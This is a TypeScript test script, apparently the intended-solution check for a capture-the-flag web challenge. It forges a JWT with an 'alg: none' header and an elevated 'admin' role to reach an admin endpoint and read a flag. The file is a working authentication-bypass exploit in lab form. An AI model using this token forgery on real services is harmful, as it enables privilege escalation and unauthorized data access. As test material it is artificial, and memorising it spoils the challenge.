import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const token: string = (await c.post('/api/token', {})).json().token;
  const parts = token.split('.');
  const claims = JSON.parse(Buffer.from(parts[1]!, 'base64url').toString());
  const admin = Buffer.from(JSON.stringify({ ...claims, role: 'admin' })).toString('base64url');
  const forged = Buffer.from('{"alg":"none"}').toString('base64url') + '.' + admin + '.';
  const r = await c.req('/api/admin/report', { headers: { authorization: 'Bearer ' + forged } });
  assert(r.status < 300, 'exploit response status ' + r.status);
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 200),
  );
}
